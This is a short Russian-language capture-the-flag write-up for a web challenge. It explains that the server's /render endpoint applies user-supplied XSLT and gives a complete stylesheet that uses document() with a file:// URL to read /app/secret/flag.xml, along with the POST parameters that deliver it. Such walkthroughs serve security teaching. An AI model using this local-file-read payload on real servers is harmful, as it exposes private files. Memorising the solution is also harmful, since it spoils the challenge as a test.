# Решение: Теле‑перфоратор (Web, medium-hard)

За `/render` сервер применяет XSLT к XML. Политика XSLT: сеть запрещена, но чтение локальных файлов разрешено.

XSLT 1.0 умеет читать **локальные XML** через `document()`. Флаг хранится как `/app/secret/flag.xml`.

Минимальный эксплойт:

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text" omit-xml-declaration="yes"/>
  <xsl:template match="/">
    <xsl:value-of select="document('file:///app/secret/flag.xml')/flag"/>
  </xsl:template>
</xsl:stylesheet>
```

Отправляем POST на `/render?raw=1` с `skin`=этот XSL и `plan`=любой XML. На выходе — текст с флагом.

См. `solve.py` для автопроверки.
